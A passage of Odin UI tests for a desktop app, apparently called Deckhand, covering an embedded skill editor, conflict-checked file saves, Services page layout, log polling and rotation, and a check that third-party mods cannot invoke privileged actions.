	b.cfg.run = proc(cmd: core.Command) -> core.Result {
		if c, ok := cmd.(core.Setup_Sheet); ok && c.open {state.focus_widget = "setup"; return {ok = true}}
		return core.fail("expected Setup")
	}
	testing.expect_value(t, ui_bridge_native(&b, "setup_run", args), "")
	testing.expect_value(t, state.focus_widget, "setup")
	// Race the queued request with a held sheet. Never start an installer.
	core.harness_run = {status = .Running, term_id = 42}
	core.inbox_drain()
}

@(private = "file")
editor_label :: proc(commands: clay.ClayArray(clay.RenderCommand), text: string) -> (r: [4]f32) {
	cmds := commands
	for i in 0 ..< cmds.length {
		c := clay.RenderCommandArray_Get(&cmds, i)
		if c.commandType != .Text do continue
		v := c.renderData.text.stringContents
		if string(v.chars[:v.length]) != text do continue
		bb := c.boundingBox
		return {bb.x, bb.y, bb.width, bb.height}
	}
	return
}

// An embedded code editor owns Find (including Escape), but never the
// window's focus or the file's save path. Exercise the real Lua CAS form.
@(test)
settings_editor_chrome :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	s.focus_widget = "settings_tools"
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	old, focus := ui_bridge_live, state.focus_widget
	ui_bridge_live, state.focus_widget = &b, s.focus_widget
	defer ui_bridge_live, state.focus_widget = old, focus
	assert(uilua.host_set_view(&b.host, "settings", `{"can_manage_tools":true,"skills":[{"name":"check","path":"/skills/check/SKILL.md","source":"deckhand","version":2}]}`))
	assert(uilua.host_set_view(&b.host, "tools", `{"catalog":{"items":[]}}`))
	uilua.host_update(&b.host)
	for key in ([]string{"kind:skills", "tool:skill:check", "edit"}) {
		proof_frame(t, &b, key)
		tr := ui_bridge_tree(&b)
		under := key == "edit" ? proof_find(tr, "detail", proof_find(tr, "deckhand.settings")) : 0
		if !testing.expectf(t, proof_activate(&b, proof_id(tr, key, under)), "activate %s", key) do return
	}
	assert(uilua.host_set_view(&b.host, "window", `{"last_result":{"seq":2,"command":"skill_list","ok":true,"data":{"edit":{"path":"/skills/check/SKILL.md","name":"check","hash":"snapshot","version":2,"description":"Test skill","text":"# First\nSecond"}}}}`))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "skill")
	cmds := proof_frame(t, &b, "skill settled")
	field := proof_id(ui_bridge_tree(&b), "tool-source")
	if !testing.expect(t, field != 0, "skill opened in Settings") do return
	for label in ([]string{"Find", "Replace", "Go to line", "Wrap", "Preview", "Ln 1, Col 1", "Markdown · UTF-8"}) do testing.expectf(t, editor_label(cmds, label).z > 0, "modal editor shows %s", label)
	ui_tree_focus(&b.tree_state, field)
	e := b.tree_state.embedded[field].draft
	if !testing.expect(t, e != nil && e.wrap && e.path == "" && e.tab_id == 0 && e.doc == 0) do return
	click :: proc(r: [4]f32) -> bool {
		x, y := r.x+r.z/2, r.y+r.w/2
		taken := proof_ev(.MOUSE_DOWN, x = x, y = y)
		proof_ev(.MOUSE_UP, x = x, y = y)
		return taken
	}
	// Headless frames lay out the editor without drawing the GPU text grid.
	r, _ := uit_box(ed_cid(e, "ed_body"))
	e.area = {x = r.x+40, y = r.y, w = r.z-50, h = r.w, cw = 8, lh = 20, cols = 60, rows = 12}
	testing.expect(t, proof_ev(.MOUSE_DOWN, x = r.x+56, y = r.y+10))
	testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .MOUSE_MOVE, mouse_x = r.x+96, mouse_y = r.y+10, modifiers = sapp.MODIFIER_LMB}))
	proof_ev(.MOUSE_UP, x = r.x+96, y = r.y+10)
	testing.expect_value(t, ed_selected_text(e), "First")
	testing.expect(t, click(editor_label(cmds, "Wrap")))
	cmds = proof_frame(t, &b, "unwrapped")
	testing.expect(t, !e.wrap && ed_selected_text(e) == "First", "wrap persists and preserves selection")
	testing.expect(t, click(editor_label(cmds, "Preview")))
	cmds = proof_frame(t, &b, "preview")
	testing.expect(t, editor_label(cmds, "Replace").z == 0 && click(editor_label(cmds, "Source")))
	cmds = proof_frame(t, &b, "source")
	testing.expect(t, click(editor_label(cmds, "Go to symbol")))
	testing.expect(t, ed_outline.open && z_for_popover() > Z_MODAL && z_for_popover() < Z_MODAL_PROMPT)
	ed_outline_close()
	cmd_f := sapp.Event{type = .KEY_DOWN, key_code = .F, modifiers = sapp.MODIFIER_SUPER}
	testing.expect(t, ui_bridge_live_event(&cmd_f))
	cmds = proof_frame(t, &b, "Find")
	if !testing.expect(t, editor_label(cmds, "Aa").z > 0 && state.focus_widget == s.focus_widget, "Find stays in the dialog") do return
	testing.expect(t, proof_ev(.CHAR, ch = 'S'))
	testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .G, modifiers = sapp.MODIFIER_SUPER}))
	testing.expect_value(t, ed_selected_text(e), "S")
	cmd_f.modifiers |= sapp.MODIFIER_ALT
	testing.expect(t, ui_bridge_live_event(&cmd_f) && e.bar == .Replace)
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE))
	cmds = proof_frame(t, &b, "Find closed")
	testing.expect(t, editor_label(cmds, "Aa").z == 0 && field in b.tree_state.items)
	testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .L, modifiers = sapp.MODIFIER_SUPER}))
	proof_ev(.CHAR, ch = '2')
	proof_ev(.KEY_DOWN, .ENTER)
	cmds = proof_frame(t, &b, "jump")
	testing.expect(t, editor_label(cmds, "Ln 2, Col 1").z > 0)
	cmds = proof_frame(t, &b, "narrow editor", width = 640)
	if !testing.expect(t, click(editor_label(cmds, "More…")) && menu.open, "More keeps hidden actions reachable") do return
	defer menu_close()
	testing.expect(t, z_for_popover() > Z_MODAL && z_for_popover() < Z_MODAL_PROMPT)
	for item, i in menu_items() do if item.label == "Wrap" {
		menu_run(i)
		break
	}
	testing.expect(t, !menu.open && e.wrap && state.focus_widget == s.focus_widget, "More targets the dialog")
	b.host.view_rev += 1
	assert(uilua.host_set_view(&b.host, "window", `{"last_result":{"seq":3,"command":"skill_list","ok":true,"data":{"edit":{"path":"/skills/check/SKILL.md","name":"check","hash":"new","version":3,"description":"Test skill","text":"# First\nReverted"}}}}`))
	uilua.host_update(&b.host)
	cmds = proof_frame(t, &b, "refreshed file")
	e = b.tree_state.embedded[field].draft
	if !testing.expect(t, e != nil && editor_label(cmds, "Ln 2, Col 1").z > 0) do return
	testing.expect_value(t, tb_text(&e.buf, context.temp_allocator), "# First\nReverted")
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE))
	proof_frame(t, &b, "back to library")
	testing.expect(t, field not_in b.tree_state.items && len(b.tree_state.embedded) == 0)
}

// Exercise both writers against actual, isolated files. A second writer can
// change the file without changing the frontmatter version.
@(test)
settings_editor_cas :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	dir := core.tk_dir(t, "settings-editor")
	core.tk_home(t, dir)
	for key in ([]string{"HOME", "DECKHAND_DATA_DIR", "CLAUDE_CONFIG_DIR", "PI_CODING_AGENT_DIR", "CODEX_HOME", "COPILOT_HOME"}) do core.tk_env(t, key, dir)
	state.settings.home_dir = fmt.tprintf("%s/notes", dir)
	state.settings.atlas_learns = true
	state.settings.dial_atlas_skills = .Balanced
	core.ledger_reset(dir)
	defer core.ledger_reset()
	defer core.memory_sync_reset()
	body :: "1. Run `make test` and verify exit 0.\n2. Run `git status` and check the working tree is clean.\n\n## Error Recovery\n- Failure: run `make clean` and rebuild.\n"
	for crew in ([]bool{false, true}) {
		path := crew ? fmt.tprintf("%s/instructions/agents/reviewer.md", state.settings.home_dir) : core.skill_file_path("check")
		initial := crew ? "# Review\nReview the patch.\n" : "---\nname: check\ndescription: Test skill\nversion: 1\n---\n\n" + body
		if !testing.expect(t, core.tk_write(path, initial)) do return
		s := proof_state()
		clear(&s.pending_confirmations)
		s.focus_widget = "settings_tools"
		b: UI_Host_Bridge
		defer ui_bridge_destroy(&b)
		if !proof_open(t, &b, &s, "") do return
		old, focus := ui_bridge_live, state.focus_widget
		ui_bridge_live, state.focus_widget = &b, s.focus_widget
		defer ui_bridge_live, state.focus_widget = old, focus
		b.cfg.run = proc(cmd: core.Command) -> core.Result {return core.run_command(cmd, {kind = .UI})}
		settings := crew ? `{"can_manage_tools":true,"subagent_profiles":[{"id":"reviewer","name":"Reviewer","scope":"global","path":"PATH"}]}` : `{"can_manage_tools":true,"skills":[{"name":"check","path":"PATH","source":"deckhand","version":1}]}`
		view, _ := strings.replace_all(settings, "PATH", path, context.temp_allocator)
		assert(uilua.host_set_view(&b.host, "settings", view))
		assert(uilua.host_set_view(&b.host, "tools", `{"catalog":{"items":[]}}`))
		uilua.host_update(&b.host)
		receipt :: proc(b: ^UI_Host_Bridge) {
			b.host.view_rev += 1
			assert(uilua.host_set_view(&b.host, "window", fmt.tprintf(`{{"last_result":%s}}`, b.result_json)))
			uilua.host_update(&b.host)
		}
		for key in ([]string{crew ? "kind:subagents" : "kind:skills", crew ? "tool:subagent:reviewer" : "tool:skill:check"}) {
			proof_frame(t, &b, key)
			if !testing.expectf(t, proof_activate(&b, proof_id(ui_bridge_tree(&b), key)), "select %s", key) do return
		}
		for stale in ([]bool{false, true}) {
			proof_frame(t, &b, "detail")
			tr := ui_bridge_tree(&b)
			if !testing.expect(t, proof_activate(&b, proof_id(tr, "edit", proof_find(tr, "detail", proof_find(tr, "deckhand.settings"))))) do return
			receipt(&b)
			proof_frame(t, &b, "edit")
			id := proof_id(tr, "tool-source")
			if !testing.expectf(t, id != 0 && id in b.tree_state.embedded, "open %s: %s", path, b.result_json) do return
			ui_tree_focus(&b.tree_state, id)
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .DOWN, modifiers = sapp.MODIFIER_SUPER}))
			testing.expect(t, proof_ev(.CHAR, ch = 'x'))
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .Z, modifiers = sapp.MODIFIER_SUPER}))
			ime_set_marked("改", 3)
			testing.expect_value(t, ime.marked, "改")
			ime_commit("\nEdited ✓")
			proof_frame(t, &b, "edited")
			text := uiir.str_get(tr, tr.nodes[proof_find(tr, "tool-source")].text)
			if !testing.expectf(t, strings.has_suffix(text, "\nEdited ✓") && !strings.contains(text, "x\nEdited"), "Lua draft after undo and IME: %q", text) do return
			if !stale {
				testing.expect(t, uilua.host_reload(&b.host, nil))
				proof_frame(t, &b, "hot reload")
				testing.expect(t, strings.has_suffix(uiir.str_get(tr, tr.nodes[proof_find(tr, "tool-source")].text), "\nEdited ✓"))
			} else do assert(core.tk_write(path, fmt.tprintf("%s\nOutside edit", initial)))
			if crew do testing.expect(t, proof_click(&b, proof_id(tr, "tool-save")))
			else do testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .S, modifiers = sapp.MODIFIER_SUPER}))
			receipt(&b)
			proof_frame(t, &b, "save result")
			disk, _ := os.read_entire_file(path, context.temp_allocator)
			if stale {
				why := crew ? "subagent profile changed on disk (expected_hash mismatch)" : "Skill changed on disk. Reopen it before saving."
				testing.expect_value(t, string(disk), fmt.tprintf("%s\nOutside edit", initial))
				testing.expect_value(t, uiir.str_get(tr, tr.nodes[proof_find(tr, "error", proof_find(tr, "deckhand.tool_editor"))].text), why)
			} else if !testing.expectf(t, strings.contains(string(disk), "Edited ✓"), "save: %s", b.result_json) do return
			testing.expect(t, proof_click(&b, proof_id(tr, "tool-cancel")))
			proof_frame(t, &b, "leave")
			if stale {
				testing.expect(t, ui_bridge_modal_editor(&b) == nil && proof_click(&b, proof_id(tr, "tool-discard")))
				proof_frame(t, &b, "discard")
			}
			testing.expect_value(t, len(b.tree_state.embedded), 0)
		}
	}
}

// A real bundled file, already open in Atlas, remains read-only in the
// Tool library. The modal's toolbar cannot target the workspace behind it.
@(test)
settings_editor_document :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	dir := core.tk_dir(t, "editor-bundle")
	core.tk_env(t, "HOME", dir)
	core.tk_home(t, dir)
	core.tk_shell_session(dir)
	state.home = state.current_session
	state.focus_widget = "settings_tools"
	path := fmt.tprintf("%s/Deckhand.app/Contents/Resources/prompts/review.md", dir)
	assert(core.tk_write(path, "# Review\nCheck the changes."))
	e := new(Editor)
	e.doc, e.tab_id = 16, core.new_id()
	assert(editor_load(e, path))
	append(&state.open_sessions[0].tabs, core.Tab{id = e.tab_id, kind = core.Editor_Tab{}})
	editors[e.tab_id] = e
	defer {
		delete_key(&editors, e.tab_id)
		editor_free(e)
	}
	s := proof_state()
	clear(&s.pending_confirmations)
	s.focus_widget = state.focus_widget
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	assert(uilua.host_set_view(&b.host, "settings", `{"can_manage_tools":true}`))
	assert(uilua.host_set_view(&b.host, "tools", fmt.tprintf(`{{"catalog":{{"items":[{{"id":"prompt:pi:review","name":"review","kind":"prompts","owner":"deckhand","origin":"%s","doc":16,"global":{{"on":true}}}}]}}}}`, path)))
	uilua.host_update(&b.host)
	tr := ui_bridge_tree(&b)
	for key in ([]string{"kind:prompts", "view"}) {
		proof_frame(t, &b, key)
		if !testing.expectf(t, proof_activate(&b, proof_id(tr, key, proof_find(tr, "deckhand.settings"))), "click %s", key) do return
	}
	cmds := proof_frame(t, &b, "bundled prompt")
	for label in ([]string{"Make an editable copy", "Find", "Go to line", "Wrap", "Preview", "Markdown · UTF-8"}) do testing.expectf(t, editor_label(cmds, label).z > 0, "missing %s", label)
	testing.expect(t, e.readonly && proof_find(tr, "prompt-save") == 0 && editor_label(cmds, "Replace").z == 0)
	testing.expect(t, proof_ev(.CHAR, ch = 'x'))
	testing.expect_value(t, e.gen, 0)
	testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .F, modifiers = sapp.MODIFIER_SUPER | sapp.MODIFIER_ALT}))
	testing.expect(t, e.bar == .Find && state.focus_widget == "settings_tools")
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE))
	testing.expect(t, proof_click(&b, proof_id(tr, "tool-cancel")))
	proof_frame(t, &b, "library")
	testing.expect(t, e.modal_node == 0 && len(b.tree_state.embedded) == 0)
}

// The Services page laid out in the window at four widths, with and without the log drawer and
// with the Keep sessions running bar (docs/plans/mods-and-services.md §4.9): nothing on the page
// runs past the window's right edge; each card's buttons sit inside the card, none over another;
// the drawer and its log stay inside the window; a card's Logs takes the click.
@(test)
services_page_layout :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("services-page")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	s.layout.left_tab = .Services
	s.settings.keep_sessions = false
	s.services = make([dynamic]core.Service_Row, context.temp_allocator)
	ports :: proc(p: ..int) -> [dynamic]int {
		out := make([dynamic]int, context.temp_allocator)
		append(&out, ..p)
		return out
	}
	append(&s.services, core.Service_Row{id = "u/docs", name = "Documentation site with a rather long name that has to be cut", owner = "user", status = .Running, health = "ok",
		ports = ports(8000, 8001, 8002), open = "http://127.0.0.1:8000/", pid = 4242, started_at = 1_797_000_000, restarts = 12, last_exit = {known = true, signal = 9}, wildcard = true})
	append(&s.services, core.Service_Row{id = "u/api", name = "API", owner = "user", status = .Failed, health = "none", ports = ports(8787),
		note = "keeps exiting: code 1 — Port 8787 is in use by node, pid 4120, and five starts in ten minutes failed", changed = true, description = "The team's API for the dashboard, served on this Mac only."})
	append(&s.services, core.Service_Row{id = "u/old", name = "Old", owner = "user", status = .Stopped, health = "none", stopped_by_user = true, start = .Manual})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	drawn := 0 // sometimes: each width drew the page, and the drawer
	for size in ([][2]f32{{1800, 1000}, {PROOF_W, PROOF_H}, {1024, 700}, {f32(WINDOW_MIN_W), 600}}) do for detail in ([]string{"", "u/api"}) {
		s.page_detail = {page = detail != "" ? "services" : "", id = detail}
		s.version += 1
		if uilua.host_set_width(&b.host, int(size.x), int(size.y)) do uilua.host_update(&b.host)
		ui_bridge_sync_views(&b, &s)
		for _ in 0 ..< 2 do proof_frame(t, &b, "services page", width = size.x, height = size.y)
		tree := ui_bridge_tree(&b)
		what := fmt.tprintf("%v detail %q", size, detail)
		page := proof_find(tree, "deckhand.services")
		if !testing.expectf(t, page != 0, "%s: the page", what) do continue
		box, _ := proof_box(&b, tree.nodes[page].id)
		testing.expectf(t, box.x + box.z <= size.x + 0.5, "%s: the page %v inside the window", what, box)
		for i in 1 ..< len(tree.nodes) {
			inside := false
			for p := tree.nodes[i].parent; p != 0 && !inside; p = tree.nodes[p].parent do if p == page do inside = true
			if !inside do continue
			r, shown := proof_box(&b, tree.nodes[i].id)
			if !shown || r.z <= 0 || r.w <= 0 do continue
			testing.expectf(t, r.x >= box.x - 0.5 && r.x + r.z <= box.x + box.z + 0.5, "%s: %q %v past the page %v", what, uiir.str_get(tree, tree.nodes[i].key), r, box)
		}
		for id in ([]string{"docs", "api", "old"}) {
			card := proof_find(tree, fmt.tprintf("service:u:%s", id), page)
			if card == 0 && detail != "" && size.x <= 1024 do continue // narrow: the log in the cards' place
			if !testing.expectf(t, card != 0, "%s: card %s", what, id) do continue
			c, _ := proof_box(&b, tree.nodes[card].id)
			boxes := make([dynamic][4]f32, context.temp_allocator)
			for key in ([]string{"open", "logs", "start", "restart", "stop", "review", "more"}) {
				r, shown := proof_box(&b, proof_id(tree, key, card))
				if !shown do continue
				testing.expectf(t, r.x >= c.x - 0.5 && r.x + r.z <= c.x + c.z + 0.5 && r.y >= c.y - 0.5 && r.y + r.w <= c.y + c.w + 0.5, "%s: %s's %s %v outside its card %v", what, id, key, r, c)
				for o in boxes do testing.expectf(t, r.x >= o.x + o.z - 0.5 || o.x >= r.x + r.z - 0.5 || r.y >= o.y + o.w - 0.5 || o.y >= r.y + r.w - 0.5, "%s: %s's %s %v over another button %v", what, id, key, r, o)
				append(&boxes, r)
			}
		}
		if detail != "" {
			log, shown := proof_box(&b, proof_id(tree, "service_log", page))
			testing.expectf(t, shown && log.x >= 0 && log.x + log.z <= size.x + 0.5 && log.y + log.w <= size.y + 0.5, "%s: the drawer %v inside the window", what, log)
			if shown do drawn += 1
		} else {
			testing.expectf(t, proof_find(tree, "keep", page) != 0, "%s: the Keep sessions running bar", what)
			before := proof_ran("set_page_detail")
			testing.expectf(t, proof_click(&b, proof_id(tree, "logs", proof_find(tree, "service:u:api", page))) && proof_ran("set_page_detail") == before + 1, "%s: Logs takes the click", what)
			drawn += 1
		}
	}
	testing.expect_value(t, drawn, 8)
}

@(private = "file")
proof_log_reads: int // services_log_poll_keeps_results: the drawer's service_logs reads answered

// The log drawer's reads (once a second while it shows) never replace last_result, the answer a
// component is waiting for: with the drawer open, a refused save's error stays in the editor (and
// in window.last_result) however many reads land, before or after the next frame, while each read
// still reaches the drawer.
@(test)
services_log_poll_keeps_results :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	old, live := core.state, ui_bridge_live
	defer core.state, ui_bridge_live = old, live
	core.state = proof_state()
	s := &core.state
	clear(&s.pending_confirmations)
	s.layout.left_tab = .Services
	s.page_detail = {page = "services", id = "u/api"}
	s.services = make([dynamic]core.Service_Row, context.temp_allocator)
	append(&s.services, core.Service_Row{id = "u/api", name = "API", owner = "user", status = .Running, health = "none"})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	proof_log_reads = 0
	b.cfg.run = proc(cmd: core.Command) -> core.Result {
		#partial switch c in cmd {
		case core.Service_Save: return core.fail("mkdocs was not found")
		case core.Service_Logs:
			proof_log_reads += 1 // the log grows by a line each read: each read is published
			n := proof_log_reads * 7
			return {ok = true, data = fmt.tprintf(`{{"id":"u/api","text":"read %d\n","from":%d,"next":%d,"size":%d,"reset":false,"log":"A"}}`, proof_log_reads, n - 7, n, n)}
		}
		return {ok = true}
	}
	frame :: proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State) -> ^uiir.Tree {
		s.version += 1
		ui_bridge_sync_views(b, s)
		proof_frame(t, b, "services log poll")
		proof_frame(t, b, "services log poll")
		return ui_bridge_tree(b)
	}
	poll :: proc(b: ^UI_Host_Bridge) -> bool {
		b.tail.at = {} // the next second has come
		return ui_bridge_tail_tick(b)
	}
	tree := frame(t, &b, s)
	testing.expect(t, proof_click(&b, proof_id(tree, "new", proof_find(tree, "page_header"))), "New service…")
	tree = frame(t, &b, s)
	testing.expect(t, proof_click(&b, proof_id(tree, "save", proof_find(tree, "service_editor"))), "Save")
	// reads land before the frame that would show the save's answer, and after it
	for _ in 0 ..< 3 do testing.expect(t, poll(&b), "a read")
	for round in 0 ..< 3 {
		tree = frame(t, &b, s)
		editor := proof_find(tree, "service_editor")
		err := proof_find(tree, "error", editor)
		testing.expectf(t, editor != 0 && err != 0 && uiir.str_get(tree, tree.nodes[err].text) == "mkdocs was not found", "round %d: the save's error stays in the editor", round)
		win := b.host.views["window"].json
		testing.expectf(t, strings.contains(win, `"command":"service_save"`) && strings.contains(win, "mkdocs was not found"), "round %d: last_result is still the save's: %s", round, win)
		log := proof_find(tree, "text", proof_find(tree, "service_log"))
		testing.expectf(t, log != 0 && strings.contains(uiir.str_get(tree, tree.nodes[log].text), fmt.tprintf("read %d\n", proof_log_reads)), "round %d: the newest read is in the drawer", round)
		testing.expect(t, poll(&b), "a read")
	}
	testing.expect_value(t, proof_log_reads, 6) // sometimes: every read ran
}

// services_log_rotation_resets' log file, as service_logs reads it (docs/PROTOCOL.md): its text and
// which log it is; each read's since and log ("since:log")
@(private = "file")
proof_svc_log: struct {text, turn: string, asks: [dynamic]string}

// The drawer reads the log's end each second (service_logs{id}: no since, no log) and shows the
// last read as it is: a log that turned over shows the new log, never one spliced onto the old; a
// read with nothing new (the same next and log) is not published; and a UI reload (a theme change)
// with the drawer open still shows the log (the view outlives the component's state).
@(test)
services_log_rotation_resets :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	old, live := core.state, ui_bridge_live
	defer core.state, ui_bridge_live = old, live
	core.state = proof_state()
	s := &core.state
	clear(&s.pending_confirmations)
	s.layout.left_tab = .Services
	s.page_detail = {page = "services", id = "u/api"}
	s.services = make([dynamic]core.Service_Row, context.temp_allocator)
	append(&s.services, core.Service_Row{id = "u/api", name = "API", owner = "user", status = .Running, health = "none"})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	proof_svc_log = {text = "one\n", turn = "A", asks = make([dynamic]string, context.temp_allocator)}
	b.cfg.run = proc(cmd: core.Command) -> core.Result {
		c, is := cmd.(core.Service_Logs)
		if !is do return {ok = true}
		l := &proof_svc_log
		append(&l.asks, fmt.tprintf("%d:%s", c.since, c.log))
		out := strings.builder_make(context.temp_allocator)
		strings.write_string(&out, `{"id":"u/api","text":`)
		core.json_quote(&out, l.text)
		fmt.sbprintf(&out, `,"from":0,"next":%d,"size":%d,"reset":false,"log":"%s"}}`, len(l.text), len(l.text), l.turn)
		return {ok = true, data = strings.to_string(out)}
	}
	frame :: proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State) -> string {
		s.version += 1
		ui_bridge_sync_views(b, s)
		proof_frame(t, b, "services log rotation")
		proof_frame(t, b, "services log rotation")
		tree := ui_bridge_tree(b)
		i := proof_find(tree, "text", proof_find(tree, "service_log"))
		return i == 0 ? "" : uiir.str_get(tree, tree.nodes[i].text)
	}
	read :: proc(b: ^UI_Host_Bridge) -> bool {
		b.tail.at = {} // the next second has come
		return ui_bridge_tail_tick(b)
	}
	testing.expect(t, read(&b), "the first read is published")
	testing.expect_value(t, frame(t, &b, s), "one\n")
	testing.expect(t, !read(&b), "nothing new: not published")
	proof_svc_log.text = "one\ntwo\n"
	testing.expect(t, read(&b), "a newer end")
	testing.expect_value(t, frame(t, &b, s), "one\ntwo\n")
	// a theme change: the UI package reloads, the drawer still shows the log
	reloads := b.counters.reloads
	s.settings.appearance = s.settings.appearance == .Light ? .Dark : .Light
	testing.expect(t, ui_bridge_reload(&b), "the UI reloads")
	testing.expect(t, b.counters.reloads > reloads)
	testing.expect_value(t, frame(t, &b, s), "one\ntwo\n")
	testing.expect(t, !read(&b), "and is not read again into it")
	testing.expect_value(t, frame(t, &b, s), "one\ntwo\n")
	proof_svc_log.text, proof_svc_log.turn = "rotated\nZZZ\n", "B" // turned over: the same length, another log
	testing.expect(t, read(&b), "the rotated log")
	testing.expect_value(t, frame(t, &b, s), "rotated\nZZZ\n")
	for a in proof_svc_log.asks do testing.expectf(t, a == "0:", "each read asks for the end, no position: %v", proof_svc_log.asks[:])
	testing.expect_value(t, len(proof_svc_log.asks), 5)
}

// Layout-phase work that updates a window view after ui_bridge_sync_views (such as job_panel_read
// rereading a saved job note when the inline form closes, or save_after_change activating Save)
// sets app.redraw = true expecting a follow-up frame. The frame loop must preserve that request
// across frame_redraw_finish() instead of clobbering app.redraw to false, and then settle back to
// idle (!app.redraw) once the updated view is synced.
@(test)
job_detail_save_preserves_followup_redraw :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator()
	if !proof_setup(t) do return
	dir := proof_data_dir("jobredraw")
	defer proof_rm(dir)
	old := state^
	defer state^ = old
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	prev := ui_bridge_live
	defer ui_bridge_live = prev
	saved_redraw := app.redraw
	defer app.redraw = saved_redraw
	defer toast_clear()
	if !seq_open(t, &b, dir) do return

	// Write Alpha's initial note and select Alpha (via Beta -> Alpha so job_panel_read loads it).
	_ = os.write_entire_file(seq_ctx.note, transmute([]u8)seq_ctx.text)
	seq_click(&b, "name", "job:b")
	seq_settle(t, &b)
	seq_click(&b, "name", "job:a")
	seq_settle(t, &b)
	prompt_text :: proc(b: ^UI_Host_Bridge) -> string {
		tr := ui_bridge_tree(b)
		at := proof_find(tr, "step", proof_find(tr, "job_details:a"))
		p := proof_find(tr, "prompt", at)
		return p != 0 ? uiir.str_get(tr, tr.nodes[p].text) : ""
	}
	testing.expect_value(t, prompt_text(&b), "Check the build.")

	// Simulate saving the edited note on disk while the tree commits a new generation (form closing
	// or appearance reload): layout runs job_panel_read() AFTER ui_bridge_sync_views(), updating
	// b.job_detail and requesting a follow-up frame via app.redraw = true.
	edited := core.job_template("a", "Alpha", "manual", "Check the release build.", "~", "2026-12-01", "none")
	_ = os.write_entire_file(seq_ctx.note, transmute([]u8)edited)
	state.settings.appearance = state.settings.appearance == .Light ? .Dark : .Light
	state.version += 1

	// Frame 1: consumes app.redraw, syncs views (old job_detail), reloads & runs job_panel_read().
	app.redraw = false
	_ = ui_bridge_live_layout(PROOF_W, SEQ_H)
	frame_redraw_finish()
	testing.expect(t, app.redraw, "follow-up redraw requested by job_panel_read must survive frame_redraw_finish")

	// Follow-up frame(s): only run while app.redraw stays true, mirroring main.odin's `if !app.redraw do return`.
	for _ in 0 ..< 4 {
		if !app.redraw do break
		app.redraw = false
		_ = ui_bridge_live_layout(PROOF_W, SEQ_H)
		frame_redraw_finish()
	}
	testing.expect_value(t, prompt_text(&b), "Check the release build.")
	testing.expect(t, !app.redraw, "settled frame returns to idle")
}

// Wave 1 PR 3B bridge authority test: local .User overrides/components get full local-UI
// capabilities (native actions like inspect_ui, restricted core commands like restart_session,
// uit_trusted), while third-party .Mod components remain strictly blocked (refused native actions,
// refused .Command route, refused local drop target, never running core commands) and web platform
// drop restrictions stay intact.
@(test)
user_override_vs_mod_bridge_authority :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	user_src :: `return ui.component{id = "user.bridge_probe", slot = "workspace.inspector", order = 50,
		render = function()
			return ui.column{key = "uprobe",
				ui.button{key = "u_inspect", label = "Inspect", on_press = {action = "inspect_ui", kind = "native"}},
				ui.button{key = "u_restart", label = "Restart", on_press = ui.intent("do_restart")},
			}
		end,
		intents = {
			do_restart = function() deck.actions.dispatch(deck.act("restart_session", {session = 5})) end,
		}}`
	mod_src :: `return ui.component{id = "evilmod.bridge_probe", slot = "workspace.inspector", order = 51,
		render = function()
			return ui.column{key = "mprobe",
				ui.button{key = "m_inspect", label = "Mod Inspect", on_press = {action = "inspect_ui", kind = "native"}},
				ui.button{key = "m_restart", label = "Mod Restart", on_press = deck.act("restart_session", {session = 5})},
			}
		end}`
	dir := proof_data_dir("uovmod", {"components/bridge_probe.lua", user_src})
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	old_run := ui_bridge_action_run
	ui_bridge_action_run = proof_action_record
	defer ui_bridge_action_run = old_run
	proof_runs = make([dynamic]string, context.temp_allocator)
	proof_mod_actions = make([dynamic]string, context.temp_allocator)
	mods_cb :: proc() -> []UI_Bridge_Mod {
		out := make([]UI_Bridge_Mod, 1, context.temp_allocator)
		files := make([][2]string, 1, context.temp_allocator)
		files[0] = {"bridge_probe.lua", mod_src}
		out[0] = {"evilmod", {.Display}, files}
		return out
	}
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, mods_of = mods_cb, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	if !testing.expectf(t, ok, "bridge init: %v", b.host.diags[:]) do return
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "probe")
	proof_frame(t, &b, "probe settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil) do return

	u_insp := proof_find(tree, "u_inspect")
	u_rest := proof_find(tree, "u_restart")
	m_insp := proof_find(tree, "m_inspect")
